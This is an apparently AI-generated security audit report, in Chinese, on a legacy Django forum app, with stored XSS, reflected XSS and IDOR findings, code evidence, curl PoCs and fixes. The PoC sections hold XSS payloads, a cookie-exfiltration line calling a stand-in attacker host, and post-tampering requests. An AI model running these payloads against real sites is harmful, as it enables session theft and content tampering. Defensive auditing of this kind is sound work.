# SecAgent 安全分析报告

- 目标仓库: `D:\code\aiAgent_my_proj\SEC4AI\ylinux_old-master`
- 提交: `unknown`
- 生成时间: 2026-12-31T01:48:47+08:00
- 模型: `deepseek-v4.1-flash-1214` (OpenAI-compatible endpoint)
- 动态目标: `http://192.168.229.128:8001`
- 分析端: 36 轮 / 停止原因 `finished`；复核端: 21 轮 / 停止原因 `finished`

> 本报告由 AI Agent 生成；发现与证据来自 Agent 分析/复核，漏洞验证 PoC 与验证效果由授权测试环境中的验证脚本/人工补充并执行。结论、证据、PoC 与复核意见仍需人类安全工程师抽查后再用于决策。

## 1. 结论摘要

- 共登记 **3** 条发现；排除复核否定后保留 **3** 条（critical 1 / high 1 / medium 1 / low 0）。
- 复核结果: ✅ 复核确认 3。
- PoC 验证状态: ⚠️ 部分验证 2，✅ 已验证 1（验证方式/观察见各条目的“验证效果”；人工动态验证记录见 `poc_lab_results.json`）。

**复核人总结**

三条发现全部复核为 confirmed，但两处 severity 定级偏高、一处 PoC 可复现性细节需修正。\n\nF-001（存储型 XSS，critical/CVSS 9.6）：链路完全成立——wiki/views.py:435 与 ydata/forms.py:46 硬编码 markup='none'；ydata/models.py:258-260 的 'none' 分支 Markdown(...).convert(ylinux_text_filter(body)) 未传 safe_mode（lib/markdown/__init__.py:188 默认 False，postprocessors/inlinepatterns 仅在 safeMode 为真时处理原始 HTML）；ylinux_text_filter 只做引用替换不转义；templates/wiki/{topic,post,editPostAJAX,replayAJAX}.html 与 wiki/utils.py:18 均 |safe 输出。建议将 CVSS 从 9.6 下调（S:C 无依据，脚本仍在同源执行），定为 high 更贴切；PoC 的 curl 未携带 CSRF token（模板走 RequestContext），若启用 CsrfViewMiddleware 会 403，且需选未锁定主题。\n\nF-002（反射型 XSS，medium/6.0）：我自行用 http_probe 复现，GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 403 且响应体为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`；/account/register/%3Cimg%20src=x%20onerror=alert(1)%3E/ 同样原样回显。视图无 login_required，路由 `(?P<key>.+)` 允许标签字符（/ 需 %2F 编码），定级合理；verification 标 verified 与实测一致。\n\nF-003（editPostAJAX IDOR，high/8.5）：确认仅 @login_required（实测未登录访问 302 到登录页），无 post.user 归属校验与 catalog.has_access，POST 直接覆盖他人 post.body 并更新 topic/catalog.last_post；同文件 edit_topic/manage_topic/del_post 均有归属校验，属遗漏。建议评分略降（S:C 无依据），且项目默认未启用 CSRF 中间件，故 PoC 可直接工作。\n\n共同问题：三条的 PoC 均依赖写请求，在只读约束下无法动态闭环，其中 F-002 已由我实测确认，F-001/F-003 仍为静态推断（第一轮如实标注 partially_verified，未冒称已验证）。

**分析 Agent 工作总结**

本次对 ylinux_old-master（Python 2 / Django 1.x 风格的论坛+知识库站点）做了定向白盒审计，已登记 3 条发现并保留 1 条待补充字段的草稿。

已提交发现：
1) F-001 [xss/high] 存储型 XSS：wiki 回复正文以 markup='none' 保存，Post.save() 的 'none' 分支调用 Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(body)) 且未传 safe_mode（lib/markdown 默认 safe_mode=False），ylinux_text_filter 只做 [A:ID]/[W:ID]/[I:ID] 替换不转义，最终 body_html 在 templates/wiki/topic.html:54/59、post.html:12、editPostAJAX.html:19、replayAJAX.html:16、app/wiki/utils.py:18 以 |safe 输出 → 任何登录用户在任意帖子植入 JS，可在浏览者（含管理员）浏览器执行。
2) F-002 [xss/high，已动态验证] 反射型 XSS：/account/password/reset/<key>/ 在 Register 不存在时用 HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) 直接拼接 URL 路径参数；register 视图（app/account/views.py:102）同样写法。http_probe 实测 GET 返回 403 且响应体为 <h1>错误的 Key ： <script>alert(1)</script> </h1>，未被转义。
3) F-003 [access_control/high，代码核实] IDOR：app/wiki/views.py editPostAJAX 只有 @login_required，取到 postID 后无 post.user==request.user 归属校验、无 catalog.has_access，直接把 POST body 存入并 save()，任意登录用户可读改全站任意帖子。同文件 edit_topic(:217)/manage_topic(:242) 都有归属校验，佐证此处为遗漏。

已做动态交叉验证（全部只读 http_probe）：GET / → 200 正常；GET /account/password/reset/<script>…</script>/ → 403 且 payload 原样回显；GET /ymedia/ → 200 返回 Django static serve 的 “Index of /” 目录列表（robots.txt, bbs/, themes/, images/, js/, 1g1gasset/, ydata/），证实 settings.py:18 DEBUG=True + urls.py:59-63 show_indexes=True 生效；GET /xmlrpc/ → 200 渲染 XML-RPC 方法文档页，证实 XMLRPC_DEBUG=True 且 /xmlrpc/ 端点对外暴露（settings.py:164-174 注册了 delete_topic/delete_all_topic/new_media/new_topic/edit_topic 等方法，new_media 用 open(target_path,'w') 直接写文件）。

因轮次预算耗尽，以下已核实但未及提交的候选项需人工复核：
- misconfiguration/medium：DEBUG=True + static.serve(show_indexes=True) 造成 /ymedia/ 目录列举与调试信息泄露（已实测，证据见上，草稿已写但提交时缺 cwe 字段）。
- lib/ylinux_xmlrpc.py: 方法只做 authenticate(username,password) 不校验权限 → 任意普通账号可 delete_all_topic 删除全站主题（批量破坏）；new_media 中 file_name/dated_path 直接拼入 open(target_path,'w').write(file_data) 且硬编码相对路径 'img'（未导入 settings），存在路径穿越/任意写入与 NameError 风险。
- app/admin/views.py:359-365 reboot()：os.system('killall -u %s' % user) 使用 os.popen 输出的当前用户（不可直接注入，但属危险的自杀式操作且仅靠 delete_catalog 权限保护）。
- app/ylab/views.py:37-46 update_post_profile()、app/ydata/views.py:117 download_attachment()：无认证的批量写库/下载接口（download_attachment 还会因硬编码 request.META['HTTP_USER_AGENT'] 令无 UA 请求 500）。
- app/account/models.py:364-367、427-430：激活/重置 key 用 sha1(random.random()[0:5] 盐 + email) 生成，随机源弱且无过期时间；app/sessions/models.py:60-71 与会话签名用 md5(pickled+SECRET_KEY)，SECRET_KEY 硬编码在仓库（settings.py:79），可离线构造任意 session；密码重置 key 与注册 key 复用同一 activation_key 字段，注册成功后置为 'ALREADY_ACTIVATED'，重置密码时若该 Register 已激活会复现旧 key。
- app/wiki/views.py:247 `if type is "delete"` 用 is 比较字符串（逻辑缺陷，可能导致删除分支不生效/误判）。

## 2. 发现总览

| ID | 标题 | 类别 | CWE | 严重性 | 置信度 | 复核 | PoC验证 | 位置 |
|---|---|---|---|---|---|---|---|---|
| F-001 | Wiki 帖子正文存储型 XSS：markup='none' 分支绕过 Markdown safe_mode，body_html 以 \|safe 原样输出 | xss | CWE-79 | critical | high | ✅ 复核确认 | ⚠️ 部分验证 | app/ydata/models.py:258 |
| F-003 | editPostAJAX 缺失归属校验：任意登录用户可修改全站任意用户的帖子（IDOR） | access_control | CWE-639 | high | high | ✅ 复核确认 | ⚠️ 部分验证 | app/wiki/views.py:447 |
| F-002 | 密码重置视图反射型 XSS：key 路径参数未经转义拼接进 HttpResponseForbidden | xss | CWE-79 | medium | high | ✅ 复核确认 | ✅ 已验证 | app/account/views.py:206 |

## 3. 详细发现

### F-001 · Wiki 帖子正文存储型 XSS：markup='none' 分支绕过 Markdown safe_mode，body_html 以 |safe 原样输出 `[critical]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要一个已登录的普通注册用户，且目标 topic 所属 Catalog 允许其访问（catalog.has_access）；open redirect/write 无其他前置条件

**问题描述**

replyAJAX/replayAJAX、add_post、editPostAJAX 均在服务端以 markup='none' 保存用户正文，Post.save() 的 'none' 分支调用 Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))，既未传 safe_mode 也未做任何 HTML 清洗。ylinux_text_filter 只做 [A:ID]/[W:ID]/[I:ID] 的替换，不做转义。随后 body_html 在模板中以 {{ post.body_html|safe }} 输出（templates/wiki/post.html:12、editPostAJAX.html:19、replayAJAX.html:16、wiki/utils.py 的 POST_MAIN:18、wiki/topic.html:54/59），|safe 关闭了 Django 自动转义，导致用户提交的 HTML/JS 原样写入页面 -> 存储型 XSS。

- **输入来源 (source)**: HTTP POST 参数 body（app/wiki/views.py:432 request.POST.get("body") 与 app/wiki/views.py:456 request.POST.get('body')，以及 AddPostForm.cleaned_data['body']）
- **危险点 (sink)**: app/ydata/models.py:260 Post.save() 的 markdown 转换（无 safe_mode）+ templates/wiki/*.html 与 app/wiki/utils.py:18 的 {{ post.body_html|safe }}
- **影响 (impact)**: 任何注册用户可在任意帖子中植入 JavaScript，脚本在所有浏览该帖子的用户（含管理员）浏览器中执行，从而窃取会话 Cookie（本项目的 SessionMiddleware 完全依赖 cookie 中的 session key）、以受害者身份发布/修改内容，形成蠕虫式传播。
- **修复建议**: 1) 统一对用户正文走 safe_mode='escape' 或使用 bleach/白名单 HTML 净化器，仅保留安全标签与属性；2) 取消 markup=='none' 分支中绕过 safe_mode 的写法（app/ydata/models.py:256 与 260 应保持一致）；3) 输出处对不可信 HTML 使用 django.utils.html.escape 之外的框架级安全标记（如 mark_safe 仅在净化后使用）；4) 模板中避免直接 |safe 渲染数据库字段。

**代码证据**

`app/ydata/models.py:258`

```python
        elif self.markup == 'none':
            #self.body_html = self.body
            self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))
```

`app/wiki/views.py:435`

```python
        post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post)
```

`lib/markdown/__init__.py:188`

```python
                 safe_mode = False, 
                 output_format=DEFAULT_OUTPUT_FORMAT):
```

`templates/wiki/topic.html:54`

```python
    {{ topic.body_html|safe }}
```

`app/wiki/utils.py:18`

```python
  <p>{{ post.body_html|safe }}</p>
```

**漏洞验证 PoC**

前置条件：拥有一个已注册并激活的普通账号 <USER>/<PASSWORD>，并在任意可访问 Catalog 下存在一个 topic（ID=T）。

1) 登录获取会话：
```bash
curl -i -c cookies.txt -X POST http://<HOST>:8001/account/ajax_login/ \
  -d 'username=<USER>&password=<PASSWORD>'
```
2) 提交带 HTML 的回复（replayAJAX 走 POST 分支，markup 强制为 'none'）：
```bash
curl -b cookies.txt -X POST 'http://<HOST>:8001/wiki/replay/<T>/' \
  --data-urlencode 'body=<img src=x onerror=alert(document.cookie)>'
```
（路由前缀见 app/wiki/urls.py 中 replayAJAX 的映射；若走 add_post：POST /wiki/add_post/<T>/ 提交 `body=<script>alert(1)</script>&markup=none`）
3) 任意用户（含管理员）访问 `GET /wiki/topic/<T>/`，服务端从 ymedia 的 <T>.html 或 Post.body_html 读取内容并以 `|safe` 直接输出，页面渲染时 onerror 触发，弹出当前站点 cookie。

预期效果：无需任何 HTML 净化，脚本在受害者浏览器执行；可用 payload 进一步为 `<img src=x onerror="fetch('//attacker/?'+document.cookie)">`。

**验证效果**（⚠️ 部分验证，方法: code_review + 静态数据流核对（未提交表单，遵循只读约束））

已逐行核实：app/wiki/views.py:432-436 将 request.POST['body'] 以 markup='none' 写入 Post；app/ydata/models.py:258-260 的 'none' 分支调用 Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(...))，未传 safe_mode，而 lib/markdown/__init__.py:185-189 中 safe_mode 默认 False，raw HTML 会被保留（preprocessors.HtmlBlockPreprocessor）；app/ydata/models.py:396-452 的 ylinux_text_filter 只做附件/引用替换不做转义；最终 templates/wiki/topic.html:54/59、templates/wiki/post.html:12、templates/wiki/editPostAJAX.html:19、templates/wiki/replayAJAX.html:16、app/wiki/utils.py:18 均以 |safe 输出。动态 PoC 需登录并提交表单，超出允许的只读探测范围。

**复核意见**（✅ 复核确认）: 独立核对了整条链路：(1) app/wiki/views.py:432 取 request.POST.get("body", None)，:435 以 markup='none' 建立 Post 并 save()，仅校验长度≥2，无任何过滤；AddPostForm（app/ydata/forms.py:46）同样硬编码 markup='none'。(2) app/ydata/models.py:258-260 的 'none' 分支调用 Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body))，未传 safe_mode；lib/markdown/__init__.py:188 默认 safe_mode=False，且只有 inlinepatterns.py:270 / postprocessors.py:47 在 self.markdown.safeMode 为真时才转义原始 HTML，故 raw HTML 经 HtmlBlockPreprocessor/htmlStash 原样保留。(3) ylinux_text_filter（app/ydata/models.py:396-452）只做 [A:]/[W:]/[I:] 引用替换，不做 HTML 转义，且它自己还会把库内 name 直接拼进 HTML，进一步证明无净化。(4) 输出侧模板均用 |safe：templates/wiki/topic.html:54、post.html:12、editPostAJAX.html:19、replayAJAX.html:16、app/wiki/utils.py:18 的 POST_MAIN，Django 自动转义被关闭。因此普通登录用户在可访问 Catalog 下发帖即可注入脚本，属存储型 XSS，成立。两点修正意见（不影响确认）：a) CVSS 9.6/critical 偏高——攻击者脚本仅在受害者浏览器上下文执行（S:C 无依据，仍是同一源站），且 HttpOnly Cookie 情形下需另行取 session；建议下调为 high（约 7-8）更贴切；b) poc 第 2 步未带 CSRF token，而模板渲染走 RequestContext(request)，若启用 CsrfViewMiddleware 该 curl 请求会被 403 拒绝，需先在 payload 中带上 csrftoken；另外 replayAJAX 对 topic.closed 的判定在 POST 分支内生效，PoC 需选未锁定主题并确保请求 body 非空，这些是 PoC 层面的疏漏而非漏洞本身不成立。verification 标注为 partially_verified（仅静态），与实际状态一致，未冒充已验证。

---

### F-003 · editPostAJAX 缺失归属校验：任意登录用户可修改全站任意用户的帖子（IDOR） `[high]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 任意已登录用户（无需对象归属、无需管理员权限），目标 Post 存在且 ID 可知（自增整数可枚举）

**问题描述**

wiki 的 editPostAJAX 视图只用了 @login_required，拿到 postID 后直接 get_object_or_404(Post, pk=postID)，没有任何 post.user == request.user 的归属校验，也未检查 catalog.has_access，随后将 POST 的 body 写入并保存。因此任意登录用户可（a）GET 分支读取任意帖子对象；（b）POST 任意篡改他人帖子正文。同文件中 edit_topic（:217）和 manage_topic（:242）都有归属校验，此处明显遗漏。

- **输入来源 (source)**: URL 路径参数 postID 与 POST 参数 body（app/wiki/urls.py:54 -> wiki.views.editPostAJAX）
- **危险点 (sink)**: app/wiki/views.py:456-460 editPostAJAX 直接 post.body = post_body; post.save()（无任何归属/权限判断）
- **影响 (impact)**: 任意登录用户可修改全站任何用户的帖子内容（包括管理员发布的公告），可植入恶意内容/诱骗链接，破坏数据完整性并可结合存储型 XSS 进一步升级。
- **修复建议**: 在 editPostAJAX 中增加归属校验，例如：
```python
if post.user != request.user and not request.user.has_perm('ydata.edit_topic'):
    return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```
并补充 catalog.has_access 检查；同时为所有写操作加上 CSRF 防护与仅 POST 修改。

**代码证据**

`app/wiki/views.py:447`

```python
@login_required
@render_to('wiki/editPostAJAX.html')
def editPostAJAX(request, postID):

    post = get_object_or_404(Post, pk = postID)
```

`app/wiki/views.py:456`

```python
    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()
```

`app/wiki/urls.py:54`

```python
    url(r'^post/(?P<postID>\d+)/editAJAX/$', 'editPostAJAX', name='editPostAJAX'),
```

`app/wiki/views.py:217`

```python
    if topic.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

**漏洞验证 PoC**

前置条件：任意已注册并激活的普通账号 <USER>/<PASSWORD>；目标 Post 的 id（遍历 1..N 即可）。

1) 登录：
```bash
curl -i -c cookies.txt -X POST http://<HOST>:8001/account/login/ajax/ \
  -d 'username=<USER>&password=<PASSWORD>'
```
2) 查看他人帖子（GET 分支无归属校验）：
```bash
curl -b cookies.txt http://<HOST>:8001/wiki/post/1/editAJAX/
```
3) 直接篡改他人帖子正文：
```bash
curl -b cookies.txt -X POST http://<HOST>:8001/wiki/post/1/editAJAX/ \
  --data-urlencode 'body=篡改后的内容'
```
预期效果：返回 200 并渲染 editPostAJAX.html，Post id=1 的 body/body_html 被替换，而 post.user 并非当前用户。
（对比：同文件 edit_topic/manage_topic 均有 `if topic.user != request.user: return HttpResponseForbidden`，说明此处缺失归属校验是缺陷而非设计。）

**验证效果**（⚠️ 部分验证，方法: code_review（对照同文件内的归属校验实现））

未执行动态写操作（环境禁止写请求）。静态核实：app/wiki/views.py:447-467 中 editPostAJAX 仅 @login_required + get_object_or_404(Post, pk=postID)，随后无条件 post.body = post_body; post.save()；而 app/wiki/views.py:217-218（edit_topic）与 :242-243（manage_topic）均有 if topic.user != request.user 拒绝分支，对比可证此处缺失归属检查。

![环境未提供浏览器截图工具；以 app/wiki/views.py:447-467 代码审查记录作为佐证](artifacts/F-003_editPostAJAX_idor_code_review.txt)

**复核意见**（✅ 复核确认）: 独立核对：app/wiki/views.py:447-467 的 editPostAJAX 仅装饰 @login_required（我实测未登录 GET /wiki/post/1/editAJAX/ 返回 302 到 /account/login/?next=...，说明确为“需登录但无进一步授权”），随后 get_object_or_404(Post, pk=postID) 后没有任何 post.user == request.user 判断，也没有 catalog.has_access 检查，POST 分支直接把请求 body 写入 post.body 并 save()，触发 Post.save() 重新生成 body_html；同时 post.topic.last_post / catalog.last_post 也被无条件改写。对照同一文件，edit_topic(:217)、manage_topic(:242) 和 del_post(:277) 都有 `if ...user != request.user: return HttpResponseForbidden(...)`，可见是遗漏而非全局设计。路由 app/wiki/urls.py:54 用 \d+ 暴露自增 ID，可枚举。因此任意登录用户可读写他人帖子，属 CWE-639 越权，成立。修正意见：cvss 8.5 略高（S:C 缺乏依据，同一应用内对象越权），建议 high（7-8）；remediation 里提到的 CSRF 防护在本项目默认未启用（settings/全仓仅在 lib/django_xmlrpc 有 csrf_exempt，无 CsrfViewMiddleware），故 PoC 的 curl 可直接工作，这一点是准确的。第一轮 verification 标为 partially_verified 且说明未做写操作，与实际一致。

---

### F-002 · 密码重置视图反射型 XSS：key 路径参数未经转义拼接进 HttpResponseForbidden `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无（无需登录，未认证即可触发的反射型 XSS）；受害者需点击攻击者提供的 URL

**问题描述**

password_reset 视图在 activation_key 查不到 Register 记录时，直接将用户可控的 URL 路径参数 key 用 % 格式化拼进 HttpResponseForbidden 的 HTML 响应，未经任何转义，属于反射型 XSS。register 视图中存在完全相同的写法。路由正则 (?P<key>.+) 允许路径中出现标签字符，且该视图没有 login_required，未认证用户即可触发。

- **输入来源 (source)**: URL 路径参数 key（app/account/urls.py:13 url(r'^password/reset/(?P<key>.+)/$', 'password_reset')）；register 视图的 key 同理（app/account/urls.py:8）
- **危险点 (sink)**: app/account/views.py:208 HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)（同模式见 app/account/views.py:102）
- **影响 (impact)**: 反射型 XSS：任何未认证攻击者构造特制的重置密码链接（或 /account/register/<key>/ 链接）诱导他人点击，脚本在目标用户浏览器执行，可窃取会话、伪造操作。
- **修复建议**: 1) 对拼接进 HttpResponse 的错误信息使用 django.utils.html.escape()，或改用模板渲染（自动转义）；2) 错误页面不回显不可信的 key；3) 两处均应改用 render_to_response 模板输出，禁止字符串拼接 HTML。

**代码证据**

`app/account/views.py:206`

```python
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/urls.py:13`

```python
    url(r'^password/reset/(?P<key>.+)/$', 'password_reset', name='password_reset'),
```

`app/account/views.py:102`

```python
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

**动态观察**

http_probe GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403
content-type: text/html; charset=utf-8
<h1>错误的 Key ： <script>alert(1)</script> </h1>

**漏洞验证 PoC**

前置条件：无。

直接发送 GET 请求（payload 不含斜杠，因此不会与 `.+` 路径段冲突）：
```bash
curl -i 'http://<HOST>:8001/account/password/reset/%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E/'
# 也可用未编码形式：
curl -i 'http://<HOST>:8001/account/password/reset/<script>alert(1)</script>/'
```
预期（且已实际观察到）：HTTP 403，响应体为
```html
<h1>错误的 Key ： <script>alert(1)</script> </h1>
```
浏览器中即执行脚本。同样可利用 /account/register/<script>...</script>/。

**验证效果**（✅ 已验证，方法: http_probe（只读 GET，实际执行））

GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 HTTP 403，Content-Type: text/html; charset=utf-8，响应体为：<h1>错误的 Key ： <script>alert(1)</script> </h1> —— payload 未被 Django 自动转义，因为视图直接用 HttpResponseForbidden 返回字符串而不是模板渲染。

![环境未提供浏览器截图工具，此处以 http_probe 原始响应文本作为佐证（内容见 observed / dynamic_evidence）](artifacts/F-002_password_reset_reflected_xss_http_probe.txt)

**复核意见**（✅ 复核确认）: 独立复核并自行动态验证：app/account/urls.py:13 的路由 `^(?P<key>.+)/$` 无字符白名单，app/account/views.py:201-208 的 password_reset 未加 login_required，激活码查不到时直接 `return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)`，绕过模板自动转义。我用 http_probe 亲自发送 GET /account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/，返回 403 且 Content-Type: text/html，响应体确为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`；再测 /account/register/%3Cimg%20src=x%20onerror=alert(1)%3E/ 同样原样回显，说明 app/account/views.py:102 的同模式确实存在。注意 URL 中 `/` 需百分号编码 %2F 才能通过正则并最终解码为 `<script>`/`</script>`，该细节第一轮的说明略有含糊，但实测可行。影响为未认证的反射型 XSS（受害者需点击链接），medium/6.0 的定级与 S:C 之类的说明（同源执行，Changed 严格来说偏高）大体合理，不构成夸大。verification 的 status=verified 与 method=http_probe 与我复现结果一致，未冒称浏览器验证。

---

## 4. 复核否定的发现

无。

## 5. 存疑或未复核的发现

无。

## 6. 范围、方法与覆盖

- **目标**: ylinux_old 的 Web 应用源码（Django 1.x / Python 2 风格）。
- **类别**: xss、csrf、访问控制/授权、认证与会话、注入、文件处理、反序列化、安全配置、开放重定向、密码学、拒绝服务（以代码证据为准）。
- **方法**: 模型自主决定工具调用顺序的 ReAct 式循环（repo_overview / list_files / search / read_file / scan_rules / submit_finding / finish；并可用 http_probe 做非破坏性 GET/HEAD）。确定性规则只提供线索；每条发现必须通过代码证据校验；随后由独立的复核 Agent 逐条确认/存疑/否定。
- **分析/复核 Agent 的动态边界**: 只允许同源 GET/HEAD；拒绝 POST/PUT/DELETE；对已知会修改全局状态的 GET 路径有拒绝名单；不登录、不使用管理员口令、不发送 Cookie。
- **PoC 验证（人工/实验室）**: 在用户授权的测试环境中，验证脚本使用测试账号登录、创建并清理专用测试数据，执行了匿名 GET、登录后 POST、XML-RPC 与浏览器级 XSS 检查；未执行 delete_all_topic、reboot 等破坏性接口。测试账号/口令不会写入报告或仓库；每条观察与清理结果见 `poc_lab_results.json`。

**分析 Agent 的覆盖声明**

已阅读并分析：settings.py（全量）、urls.py（全量）、app/account/{views.py, models.py(部分), forms.py, urls.py, decorators.py, __init__.py}、app/wiki/{views.py, urls.py, utils.py}、app/ydata/{views.py, forms.py, models.py, util.py, urls.py}、app/admin/{views.py(320-481), urls.py}、app/ylab/{views.py, urls.py}、app/home/views.py、app/sessions/{models.py, middleware.py}、lib/ylinux_xmlrpc.py、lib/markdown/__init__.py（__init__ 与 safe_mode 相关）、templates/wiki/topic.html，以及 AST 扫描给出的 31 条线索中所有模板 |safe 点与 AUTH/deserialization/COMMAND_INJECTION 线索。

已执行的动态验证（只读 GET）：/、/ymedia/、/xmlrpc/、/account/password/reset/<payload>/。

未覆盖/未完成：app/bbs、app/blog、app/me 的视图与模板；app/admin/views.py 前半部分（权限/用户/组管理视图）；app/ydata/models.py Attachment 的 get_absolute_path/download 逻辑与 CSRF 全局配置（本项目 middleware 无 CsrfViewMiddleware，所有写操作均无 CSRF 防护，但未逐点提交）；Markdown 扩展 fenced_code 的代码块内容是否也被放行原始 HTML 未做动态验证（审计环境禁止提交表单）。

**复核 Agent 的覆盖声明**

app/wiki/views.py（1-100、200-300、400-467）、app/wiki/urls.py、app/wiki/utils.py、app/ydata/models.py（120-200、235-300、380-452）、app/ydata/forms.py（markup 相关行）、app/ydata/util.py（render_to/render_to_response、urlize 与 ExcludeTagsHTMLParser）、app/account/views.py（85-130、190-235）、app/account/urls.py、app/account/decorators.py、templates/wiki/topic.html、post.html、lib/markdown/__init__.py（170-230 与 safe_mode 用法 grep）、全仓 grep Csrf；动态验证：http_probe /account/password/reset/<script>/、/account/register/<img>/、/wiki/post/1/editAJAX/（未登录 302）。

**未决问题（分析 Agent）**

1) 环境未提供浏览器截图工具，所有 HIGH 级发现的 verification.screenshot 用 http_probe 原始响应文本/代码审查记录路径替代，需人工补截图。2) F-001 的存储型 XSS 未做动态验证（需登录 + 提交表单，超出只读约束），仅完成代码数据流核实。3) misconfiguration/DEBUG+/ymedia/ 目录列举已实测但提交时因缺 cwe 字段失败，待重提（cwe=CWE-489，cvss 5.3）。4) XML-RPC delete_all_topic / new_media 的写文件路径与权限模型需进一步确认（has_auth 只验证凭据，不校验 is_superuser/permission）。5) 本项目完全无 CSRF 中间件，是否需要单独作为一条 csrf 发现提交需裁决。

## 7. 过程可追溯性

- 分析端工具调用统计: finish=1, http_probe=4, submit_finding=7
- 复核端工具调用统计: finish_review=1, http_probe=3, submit_review=3
- 分析端读取的文件数: 26
  - `app/account/__init__.py`，`app/account/decorators.py`，`app/account/forms.py`，`app/account/models.py`，`app/account/urls.py`，`app/account/views.py`，`app/admin/urls.py`，`app/admin/views.py`，`app/home/views.py`，`app/sessions/middleware.py`，`app/sessions/models.py`，`app/wiki/urls.py`，`app/wiki/utils.py`，`app/wiki/views.py`，`app/ydata/forms.py`，`app/ydata/models.py`，`app/ydata/urls.py`，`app/ydata/util.py`，`app/ydata/views.py`，`app/ylab/urls.py`，`app/ylab/views.py`，`lib/markdown/__init__.py`，`lib/ylinux_xmlrpc.py`，`settings.py`，`templates/wiki/topic.html`，`urls.py`
- 动态探测次数: 7

| # | 方法 | 路径 | 状态码 | Location |
|---|---|---|---|---|
| 1 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 2 | GET | `/` | 200 |  |
| 3 | GET | `/xmlrpc/` | 200 |  |
| 4 | GET | `/ymedia/` | 200 |  |
| 5 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 6 | GET | `/account/register/%3Cimg%20src=x%20onerror=alert(1)%3E/` | 403 |  |
| 7 | GET | `/wiki/post/1/editAJAX/` | 302 | http://192.168.229.128:8001/account/login/?next=/wiki/post/1/editAJAX/ |

- 完整对话/工具参数与结果见 `trace.jsonl`；结构化发现见 `findings.json`；运行元数据见 `run.json`。

## 附录 A. 确定性规则线索（未作为结论）

这些线索用于提示模型可能的风险点，均未被直接当漏洞提交；只有经过代码核实并通过证据校验的条目才可能进入发现列表。

| 规则 | 位置 | 类别 | 提示 |
|---|---|---|---|
| django_safe_filter | `templates/bbs/topic.html:23` | xss | {{ topic.body_html\|safe }} |
| django_safe_filter | `templates/bbs/topic.html:30` | xss | {{ p.body_html\|safe }} |
| django_safe_filter | `templates/wiki/editPostAJAX.html:19` | xss | {{ post.body_html\|safe }} |
| django_safe_filter | `templates/wiki/post.html:12` | xss | <p>{{ post.body_html\|safe }}</p> |
| django_safe_filter | `templates/wiki/replayAJAX.html:16` | xss | {{ post.body_html\|safe }} |
| django_safe_filter | `templates/wiki/topic.html:54` | xss | {{ topic.body_html\|safe }} |
| django_safe_filter | `templates/wiki/topic.html:59` | xss | {{ POST_HTML\|safe }} |
| markup_none_bypass | `app/wiki/views.py:435` | xss | post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post) |
| markup_none_bypass | `app/ydata/forms.py:46` | xss | post = Post(topic=self.topic, user=self.user, user_ip=self.ip, markup='none', body=self.cleaned_data['body']) |
| markup_none_bypass | `app/ydata/models.py:258` | xss | elif self.markup == 'none': |
| os_command_execution | `app/admin/views.py:362` | injection | user=os.popen('whoami').read().strip() |
| os_command_execution | `app/admin/views.py:363` | injection | os.system('killall -u %s' % user) |
| unauthenticated_state_change | `app/account/views.py:167` | access_control | def password_reset_request  @render_to('account/password_reset_request.html') |
| unauthenticated_state_change | `app/account/views.py:202` | access_control | def password_reset  @render_to('account/password_reset.html') |
| unauthenticated_state_change | `app/wiki/views.py:396` | access_control | def replayAJAX  @render_to('wiki/replayAJAX.html') |
| unauthenticated_state_change | `app/ydata/views.py:117` | access_control | def download_attachment |
| unauthenticated_state_change | `app/ylab/views.py:37` | access_control | def update_post_profile |
| xmlrpc_authenticated_delete | `lib/ylinux_xmlrpc.py:47` | access_control | def delete_topic |
| xmlrpc_authenticated_delete | `lib/ylinux_xmlrpc.py:60` | access_control | def delete_all_topic |
| markdown_without_safe_mode | `app/ydata/models.py:198` | xss | Markdown(extensions=['fenced_code']).convertFile(input=self.body_path, |
| markdown_without_safe_mode | `app/ydata/models.py:260` | xss | self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body)) |
| http_response_string_format | `app/account/views.py:102` | xss | return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) |
| http_response_string_format | `app/account/views.py:208` | xss | return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) |
| http_response_string_format | `app/account/views.py:213` | xss | return HttpResponseForbidden(u'<h2>无此 email 注册的用户 ： %s </h2>' % register.email) |
| http_response_string_format | `app/admin/views.py:400` | xss | return HttpResponse("%s" % form.errors) |
| http_response_string_format | `app/admin/views.py:481` | xss | return HttpResponse(u'发送邮件成功： %s' % ret) |
| pickle_loads | `app/sessions/models.py:67` | deserialization | return pickle.loads(pickled) |
